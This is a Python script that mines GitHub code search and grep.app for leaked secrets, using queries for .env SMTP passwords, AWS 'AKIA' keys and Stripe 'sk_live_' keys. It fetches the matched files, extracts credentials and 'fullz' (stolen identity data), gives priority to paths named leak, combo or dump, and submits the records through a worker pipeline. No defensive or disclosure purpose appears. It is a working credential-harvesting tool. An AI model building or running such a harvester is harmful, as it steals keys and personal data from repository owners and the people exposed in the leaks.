#!/usr/bin/env python3
import os, re, sys, json, time, urllib.parse
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import common as c
import submit

def gh_search_code(query, page=1, per_page=100):
    token = c.github_token()
    if not token:
        return []
    url = "https://api.github.com/search/code?" + urllib.parse.urlencode({"q": query, "per_page": per_page, "page": page, "sort": "indexed", "order": "desc"})
    headers = {"Authorization": "Bearer " + token, "Accept": "application/vnd.github.text-match+json", "X-GitHub-Api-Version": "2022-11-28"}
    try:
        return c.http_json(url, headers=headers, timeout=30, retries=2).get("items", []) or []
    except Exception:
        return []

def grep_app(query, page=1):
    url = "https://grep.app/api/search?" + urllib.parse.urlencode({"q": query, "page": page})
    try:
        data = c.http_json(url, timeout=25, retries=1)
        hits = data.get("hits", {}).get("hits", []) or []
        out = []
        for h in hits:
            repo = h.get("repo", {}).get("raw", "") if isinstance(h.get("repo"), dict) else str(h.get("repo", ""))
            path = h.get("path", {}).get("raw", "") if isinstance(h.get("path"), dict) else str(h.get("path", ""))
            snippet = h.get("content", {}).get("snippet", "") if isinstance(h.get("content"), dict) else ""
            snippet = re.sub(r"<[^>]+>", "", snippet)
            out.append({"repo": repo, "path": path, "snippet": snippet, "url": "https://github.com/%s/blob/HEAD/%s" % (repo, path)})
        return out
    except Exception:
        return []

def queries():
    path = os.path.join(c.ROOT, "config", "seeds", "alpha.txt")
    out = []
    if os.path.exists(path):
        for line in open(path, encoding="utf-8"):
            line = line.strip()
            if line and not line.startswith("#") and not line.startswith("http"):
                out.append(line)
    return out or ["SMTP_PASS filename:.env", "AKIA", "sk_live_"]

def fetch_raw(repo, path):
    for ref in ("HEAD",):
        url = "https://raw.githubusercontent.com/%s/%s/%s" % (repo, ref, urllib.parse.quote(path))
        try:
            body = c.http_text(url, timeout=7, retries=0, max_bytes=300000)
            if body and not body.startswith("404"):
                return body, url
        except Exception:
            continue
    return "", ""

def collect(worker="alpha", limit=60, state=None, cache_dir=None, query_subset=None):
    out = []
    state = state if state is not None else {}
    existing_keys = {(r.get("category"), r.get("primary_key")) for r in c.read_jsonl(os.path.join(c.ROOT, "out", worker, "records.jsonl"))}
    def add(recs):
        n = 0
        for r in recs:
            k = (r["category"], r["primary_key"])
            if k in existing_keys:
                continue
            existing_keys.add(k)
            out.append(r)
            n += 1
            if len(out) >= limit:
                return n
        return n
    qs = query_subset or queries()
    idx = int(state.get("gh_query_index", 0))
    page = int(state.get("gh_page", 1))
    rounds = 0
    t_start = time.time()
    while len(out) < limit and rounds < 6 and (time.time() - t_start) < 70:
        rounds += 1
        q = qs[idx % len(qs)]
        items = gh_search_code(q, page=page, per_page=100)
        used_api = True
        if not items:
            used_api = False
            hits = grep_app(q, page=page)
            for h in hits:
                if len(out) >= limit:
                    break
                recs = c.extract_generic_records(h["snippet"], h["url"], "github", worker, repo=h["repo"], path=h["path"], include_fullz=True, max_creds=12, max_secrets=10)
                add(recs)
        else:
            fetched = 0
            for item in items:
                if len(out) >= limit:
                    break
                repo = item.get("repository", {}).get("full_name", "")
                path = item.get("path", "")
                html_url = item.get("html_url", "https://github.com/%s/blob/HEAD/%s" % (repo, path))
                # Prefer raw fetch for full context; skip huge/binary extensions
                body = ""
                raw_url = html_url
                if not re.search(r"\.(png|jpg|jpeg|gif|pdf|zip|gz|ico|woff2?|ttf|mp4|exe|so|dll|jar|class|map)$", path, re.I) and fetched < 10 and (time.time() - t_start) < 55:
                    body, raw_url = fetch_raw(repo, path)
                    fetched += 1
                if not body:
                    frags = item.get("text_matches", []) or []
                    body = "\n".join(re.sub(r"<[^>]+>", "", f.get("fragment", "")) for f in frags)
                if not body:
                    continue
                recs = c.extract_generic_records(body[:400000], html_url, "github", worker, repo=repo, path=path, include_fullz=bool(re.search(r"fullz|leak|combo|dump|csv|txt", path + " " + q, re.I)), max_creds=25, max_secrets=20)
                add(recs)
                if fetched >= 12:
                    break
            if not used_api:
                pass
        # advance cursor
        if page >= 2 or not items:
            idx += 1
            page = 1
        else:
            page += 1
        state["gh_query_index"] = idx % len(qs)
        state["gh_page"] = page
        time.sleep(2.2)
        if len(items) < 100 and page == 1:
            idx += 1
            state["gh_query_index"] = idx % len(qs)
    return out[:limit]

def submit_records(worker, records, limit=None):
    added = 0
    for r in records:
        if limit and added >= limit:
            break
        ok, errs = submit.submit_record(worker, r)
        if ok:
            added += 1
    return added

if __name__ == "__main__":
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument("--worker", default="alpha")
    ap.add_argument("--limit", type=int, default=40)
    args = ap.parse_args()
    recs = collect(args.worker, args.limit)
    print(json.dumps({"collected": len(recs), "submitted": submit_records(args.worker, recs)}))
